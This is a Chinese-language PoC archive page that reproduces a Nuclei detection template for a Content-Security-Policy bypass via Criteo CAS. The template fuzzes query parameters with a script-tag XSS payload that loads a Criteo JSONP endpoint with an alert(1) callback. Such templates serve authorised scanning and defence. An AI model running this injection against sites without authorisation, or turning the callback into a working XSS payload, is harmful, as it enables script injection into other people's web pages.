---
title: 'criteo-cas-csp-bypass: Content-Security-Policy Bypass - Criteo CAS'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Criteo CAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/criteo-cas-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/bYO9RXw5KqcHV0AESOt3fF-9xMquz9XQ0aZ-a0MTix-Z4DJPD95tA_27BKcTB_soDDUzkQWoV7PLHavbMXwaJaIws6B9eoCEsGvmaTicudj-h-c
references:
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://securinglaravel.com/security-tip-bypassing-content-security-policy-with-base/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://payatu.com/blog/content-security-policy/
- https://developers.criteo.com/
- https://www.criteo.com/privacy/disable-criteo-services-on-internet-browsers/
---

# criteo-cas-csp-bypass: Content-Security-Policy Bypass - Criteo CAS

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bYO9RXw5KqcHV0AESOt3fF-9xMquz9XQ0aZ-a0MTix-Z4DJPD95tA_27BKcTB_soDDUzkQWoV7PLHavbMXwaJaIws6B9eoCEsGvmaTicudj-h-c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Criteo CAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: criteo-cas-csp-bypass

info:
  name: Content-Security-Policy Bypass - Criteo CAS
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,criteo-cas,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "criteo.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: criteo_cas_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://cas.criteo.com/delivery/0.1/napi.jsonp?zoneid=377600&callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "criteo_cas_csp_xss == true"
# digest: 490a00463044022079f59031cd16a4978a2ba0e251b2dbdc577c322506a69ecff5e05ec5a799e87902200bf3472afb938c6d62a8119ea6cb017a44eadc4e0842d18352f29dfbe1bb1c3c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_criteo-cas-csp-bypass-content-security-policy-bypass-criteo-cas.yaml`](../../pocs/2025/2025_criteo-cas-csp-bypass-content-security-policy-bypass-criteo-cas.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/criteo-cas-csp-bypass.yaml
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://securinglaravel.com/security-tip-bypassing-content-security-policy-with-base/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://payatu.com/blog/content-security-policy/
- https://developers.criteo.com/
- https://www.criteo.com/privacy/disable-criteo-services-on-internet-browsers/
